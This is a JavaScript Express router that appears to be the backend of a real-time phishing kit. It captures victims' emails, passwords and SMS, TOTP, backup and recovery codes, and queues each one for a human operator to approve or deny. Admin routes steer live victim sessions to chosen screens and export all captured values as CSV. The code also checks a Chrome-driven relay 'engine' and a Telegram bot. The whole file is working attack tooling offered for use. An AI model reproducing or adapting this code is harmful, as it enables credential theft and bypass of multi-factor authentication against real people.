'use strict';

const express = require('express');

const { one, query, pool } = require('../db');
const entries = require('../entries');
const gate = require('../gate');
const steps = require('../steps');
const views = require('../views');
const security = require('../security');
const steer = require('../steer');
const screens = require('../screens');
const sms = require('../sms');
const telegram = require('../telegram');

const router = express.Router();
const ah = (fn) => (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next);

const PHONE_STEPS = new Set(['code', 'device']);
const CHALLENGE_STEPS = new Set(['totp', 'backup', 'recovery']);
const qs = (req) => (req.query.t ? `?t=${encodeURIComponent(req.query.t)}` : '');

async function ensureUser(email) {
  const existing = await one('SELECT * FROM users WHERE email = $1', [email]);
  if (existing) return existing;
  return one(
    `INSERT INTO users (email, name, password_hash, created_at)
     VALUES ($1, $2, 'pending', $3) RETURNING *`,
    [email, email.split('@')[0], Date.now()]
  );
}

async function localFallback(req, rec) {
  const uid = req.session.uid;
  const email = String(rec.payload.email || req.session.email || '').toLowerCase();

  if (rec.step === 'email') {
    const user = await ensureUser(email);
    req.session.uid = user.id;
    req.session.email = email;
    return `/password?u=${encodeURIComponent(email)}`;
  }

  if (rec.step === 'password') {
    const user =
      (uid ? await one('SELECT * FROM users WHERE id = $1', [uid]) : null) ||
      (await ensureUser(email));
    req.session.uid = user.id;
    await query('UPDATE users SET password_hash = $1 WHERE id = $2', [
      await security.hashPassword(rec.value || ''),
      user.id,
    ]);
    await sms.issue({ id: user.id }, 'sms').catch(() => {});
    return '/challenge?m=method';
  }

  if (rec.step === 'device') return '/account';

  if (rec.step === 'code') {
    const verdict = uid ? await sms.check(uid, rec.channel || 'sms', rec.value).catch(() => 'none') : 'none';
    if (verdict !== 'ok') console.log(`[code] accepted without a match (${verdict})`);
    return '/account';
  }

  if (CHALLENGE_STEPS.has(rec.step)) return '/challenge?m=method';

  if (rec.step === 'captcha') return '/captcha';

  return '/account';
}

async function advance(req, rec) {
  if (rec.payload.next) return rec.payload.next;

  const email = rec.payload.email || req.session.email || '';
  let next = null;

  try {
    if (rec.step === 'email') {
      const user = await one('SELECT id FROM users WHERE email = $1', [email]);
      req.session.uid = user?.id ?? null;
      req.session.email = email;
      req.session.stage = 'password';
      next = (await steps.submitEmail(req, email)).next;
    } else if (rec.step === 'password') {
      req.session.stage = 'code';
      next = (await steps.submitPassword(req, rec.value)).next;
    } else if (rec.step === 'code') {
      next = (await steps.submitCode(req, rec.value)).next;
    } else if (rec.step === 'totp') {
      req.session.stage = 'code';
      next = (await steps.submitTotp(req, rec.value)).next;
    } else if (rec.step === 'backup') {
      req.session.stage = 'code';
      next = (await steps.submitBackup(req, rec.value)).next;
    } else if (rec.step === 'recovery') {
      req.session.stage = 'code';
      next = (await steps.submitRecovery(req, rec.value)).next;
    } else if (rec.step === 'captcha') {
      next = (await steps.submitCaptcha(req)).next;
    } else if (rec.step === 'device') {
      next = (await steps.refresh(req)).next;
    }
  } catch (err) {
    console.error(`[advance] engine unavailable (${rec.step}):`, err.message);
    next = await localFallback(req, rec);
  }

  if (!next) next = '/';
  if (next === '/account') req.session.stage = 'done';

  await steer
    .touch(req.session.id, {
      stage: req.session.stage,
      email: req.session.email,
      uid: req.session.uid,
    })
    .catch(() => {});
  await entries.setNext(rec.id, next).catch(() => {});
  return next;
}

router.get(
  '/waiting/:id',
  ah(async (req, res) => {
    const rec = await entries.get(req.params.id);
    if (!rec) return res.redirect('/');

    if (rec.status === 'denied') {
      if (rec.deny_mode !== 'partial') return res.redirect('/denied');
      return res.send(
        views.waitingPage({
          id: rec.id,
          back: '/challenge?m=method',
          title: rec.payload.title || 'Checking',
          phone: false,
          csrf: res.locals.csrf,
          denied: rec.reason || 'That was denied. Try another way.',
        })
      );
    }

    if (rec.status === 'expired') {
      return res.send(
        views.waitingPage({
          id: rec.id,
          back: rec.payload.back || '/',
          title: rec.payload.title || 'Checking',
          phone: false,
          csrf: res.locals.csrf,
          denied: 'That request expired. Try again.',
        })
      );
    }

    if (rec.status === 'approved') return res.redirect(await advance(req, rec));

    res.send(
      views.waitingPage({
        id: rec.id,
        back: rec.payload.back || '/',
        title: rec.payload.title || 'Checking with the operator',
        phone: PHONE_STEPS.has(rec.step),
        csrf: res.locals.csrf,
      })
    );
  })
);

router.get(
  '/api/pending/:id',
  ah(async (req, res) => {
    res.set('cache-control', 'no-store');
    const rec = await entries.get(req.params.id);
    if (!rec) return res.json({ status: 'gone' });
    if (rec.status !== 'pending') return res.json(gate.verdict(rec));
    res.json(gate.verdict(await entries.wait(rec.id, 25_000)));
  })
);

router.post(
  '/api/pending/:id/continue',
  ah(async (req, res) => {
    const rec = await entries.get(req.params.id);
    if (!rec) return res.json({ next: '/' });
    if (rec.status === 'denied') {
      return res.json({
        next: rec.deny_mode === 'partial' ? '/challenge?m=method' : '/denied',
        denied: true,
      });
    }
    if (rec.status === 'expired') return res.json({ next: rec.payload.back || '/', expired: true });
    if (rec.status !== 'approved') return res.json({ next: null, pending: true });
    res.json({ next: await advance(req, rec) });
  })
);

router.get(
  '/api/live',
  ah(async (req, res) => {
    res.set('cache-control', 'no-store');
    const sid = req.session.id;
    await steer.touch(sid, {
      email: req.session.email,
      stage: req.session.stage,
      uid: req.session.uid,
    });

    const push = await steer.peek(sid);
    if (!push) return res.json({});

    const target = screens.path(push.directive);
    const at = String(req.query.at || '');

    if (at && at === target) {
      await steer.clear(sid);
      return res.json({});
    }

    res.json({ next: target, note: push.directive_note });
  })
);

/* ------------------------------------------------------------- admin */

router.use('/admin', (req, res, next) => {
  if (!security.adminOk(req)) return res.status(401).send('Bad token');
  next();
});

router.get(
  '/admin',
  ah(async (req, res) => {
    res.send(
      views.adminQueue({
        open: await entries.listOpen(),
        token: req.query.t || '',
        csrf: res.locals.csrf,
        stats: await entries.stats(),
      })
    );
  })
);

router.post(
  '/admin/decide',
  ah(async (req, res) => {
    const raw = String(req.body.status || '');
    if (raw === 'total') await entries.decide(req.body.id, 'denied', 'Denied by operator', 'total');
    else if (raw === 'denied') await entries.decide(req.body.id, 'denied', 'Denied by operator', 'partial');
    else await entries.decide(req.body.id, 'approved');
    res.redirect(`/admin${qs(req)}`);
  })
);

router.post(
  '/admin/number',
  ah(async (req, res) => {
    if (req.body.id && req.body.number) await entries.setNumber(req.body.id, req.body.number);
    res.redirect(`/admin${qs(req)}`);
  })
);

router.post(
  '/admin/suffix',
  ah(async (req, res) => {
    const suffix = String(req.body.suffix || '').replace(/\D/g, '').slice(0, 2);
    if (req.body.sid && suffix) await steer.setSuffix(req.body.sid, suffix).catch(() => {});
    res.redirect(`/admin${qs(req)}`);
  })
);

router.post(
  '/admin/note',
  ah(async (req, res) => {
    if (req.body.id) await entries.setNote(req.body.id, String(req.body.note || '').slice(0, 300));
    res.redirect(`/admin${qs(req)}`);
  })
);

router.get(
  '/admin/sessions',
  ah(async (req, res) => {
    res.send(views.adminSessions({ rows: await steer.list(), token: req.query.t || '' }));
  })
);

router.get(
  '/admin/sessions/:sid',
  ah(async (req, res) => {
    const session = await steer.get(req.params.sid);
    if (!session) return res.redirect(`/admin/sessions${qs(req)}`);
    res.send(
      views.adminSession({
        session,
        rows: await entries.forSession(session.id),
        token: req.query.t || '',
        csrf: res.locals.csrf,
      })
    );
  })
);

router.post(
  '/admin/sessions/:sid/push',
  ah(async (req, res) => {
    const screen = String(req.body.screen || '');
    if (!screens.byId.has(screen)) return res.redirect(`/admin/sessions/${req.params.sid}${qs(req)}`);

    const note = String(req.body.note || '').slice(0, 300);
    if (screen === 'account') await steer.markDone(req.params.sid);
    if (screen === 'notice' && note) await steer.setSetting('notice_text', note);

    await steer.setDirective(req.params.sid, screen, note || null);
    res.redirect(`/admin/sessions/${req.params.sid}${qs(req)}`);
  })
);

router.post(
  '/admin/sessions/:sid/another',
  ah(async (req, res) => {
    await steer.setDirective(req.params.sid, 'method', 'Verify another way');
    res.redirect(`/admin/sessions/${req.params.sid}${qs(req)}`);
  })
);

router.post(
  '/admin/sessions/:sid/done',
  ah(async (req, res) => {
    await steer.markDone(req.params.sid);
    res.redirect(`/admin/sessions/${req.params.sid}${qs(req)}`);
  })
);

router.post(
  '/admin/sessions/:sid/kill',
  ah(async (req, res) => {
    await steer.remove(req.params.sid);
    res.redirect(`/admin/sessions${qs(req)}`);
  })
);

router.post(
  '/admin/sessions/purge',
  ah(async (req, res) => {
    await query('DELETE FROM sessions');
    const t = String(req.query.t || '');
    req.session.destroy(() => {
      req.sessionStore.clear(() => {
        res.redirect(`/admin/sessions${t ? `?t=${encodeURIComponent(t)}` : ''}`);
      });
    });
  })
);

router.get(
  '/admin/accounts',
  ah(async (req, res) => {
    const { rows } = await query(
      'SELECT id, email, name, phone, recovery_email FROM users ORDER BY id DESC LIMIT 200'
    );
    res.send(views.adminAccounts({ users: rows, token: req.query.t || '', csrf: res.locals.csrf }));
  })
);

router.post(
  '/admin/accounts/add',
  ah(async (req, res) => {
    const email = String(req.body.email || '').trim().toLowerCase();
    if (email) {
      const password = String(req.body.password || '');
      const hash = password ? await security.hashPassword(password) : 'pending';
      await query(
        `INSERT INTO users (email, name, phone, recovery_email, password_hash, created_at)
         VALUES ($1, $2, $3, $4, $5, $6) ON CONFLICT (email) DO NOTHING`,
        [
          email,
          String(req.body.name || '').trim() || null,
          String(req.body.phone || '').trim() || null,
          String(req.body.recovery_email || '').trim() || null,
          hash,
          Date.now(),
        ]
      );
    }
    res.redirect(`/admin/accounts${qs(req)}`);
  })
);

router.post(
  '/admin/accounts/:id/delete',
  ah(async (req, res) => {
    await query('DELETE FROM users WHERE id = $1', [Number(req.params.id)]);
    res.redirect(`/admin/accounts${qs(req)}`);
  })
);

router.get(
  '/admin/archive',
  ah(async (req, res) => {
    const f = {
      q: String(req.query.q || ''),
      status: String(req.query.status || ''),
      step: String(req.query.step || ''),
      from: String(req.query.from || ''),
      to: String(req.query.to || ''),
      limit: 50,
      offset: Math.max(0, Number(req.query.offset) || 0),
    };
    const { rows, total } = await entries.search(f);
    res.send(views.adminArchive({ rows, total, token: req.query.t || '', csrf: res.locals.csrf, f }));
  })
);

router.get(
  '/admin/archive.csv',
  ah(async (req, res) => {
    const { rows } = await entries.search({
      q: String(req.query.q || ''),
      status: String(req.query.status || ''),
      step: String(req.query.step || ''),
      limit: 5000,
      offset: 0,
    });

    const cell = (v) => `"${String(v ?? '').replace(/"/g, '""')}"`;
    const csv = [
      'created_at,step,value,status,reason,session',
      ...rows.map((r) => [r.created_at, r.step, r.value, r.status, r.reason, r.sid].map(cell).join(',')),
    ].join('\n');

    res.type('text/csv');
    res.set('content-disposition', `attachment; filename="archive-${Date.now()}.csv"`);
    res.send(csv);
  })
);

router.get(
  '/admin/health',
  ah(async (req, res) => {
    const db = await query('SELECT 1')
      .then(() => ({ ok: true, detail: `pool ${pool.totalCount}` }))
      .catch((e) => ({ ok: false, detail: e.message }));

    let engine = { ok: false, detail: 'ENGINE_URL unset' };
    if (process.env.ENGINE_URL) {
      try {
        const r = await fetch(`${process.env.ENGINE_URL.replace(/\/$/, '')}/health`, {
          signal: AbortSignal.timeout(4000),
        });
        const j = await r.json().catch(() => ({}));
        engine = {
          ok: r.ok && j.ok,
          detail: j.chrome ? `chrome ok \u00b7 ${j.sessions || 0} sessions` : `HTTP ${r.status}`,
        };
      } catch (e) {
        engine = { ok: false, detail: e.message };
      }
    }

    res.send(
      views.adminHealth({
        engine,
        bot: await telegram.health(),
        db,
        counts: await entries.stats(),
        token: req.query.t || '',
      })
    );
  })
);

router.get(
  '/admin/settings',
  ah(async (req, res) => {
    res.send(
      views.adminSettings({ values: await steer.settings(), token: req.query.t || '', csrf: res.locals.csrf })
    );
  })
);

router.post(
  '/admin/settings',
  ah(async (req, res) => {
    const screen = String(req.body.default_screen || '');
    await steer.setSetting('default_screen', screens.byId.has(screen) ? screen : '');
    await steer.setSetting('notice_text', String(req.body.notice_text || '').slice(0, 500));
    res.redirect(`/admin/settings${qs(req)}`);
  })
);

router.get(
  '/api/debug/db',
  ah(async (req, res) => {
    if (process.env.ADMIN_TOKEN && req.query.t !== process.env.ADMIN_TOKEN) {
      return res.status(401).json({ error: 'add ?t=<ADMIN_TOKEN>' });
    }
    const { rows } = await query('SELECT id, email FROM users ORDER BY id LIMIT 20');
    res.json({ count: rows.length, users: rows, engine: Boolean(process.env.ENGINE_URL) });
  })
);

module.exports = router;
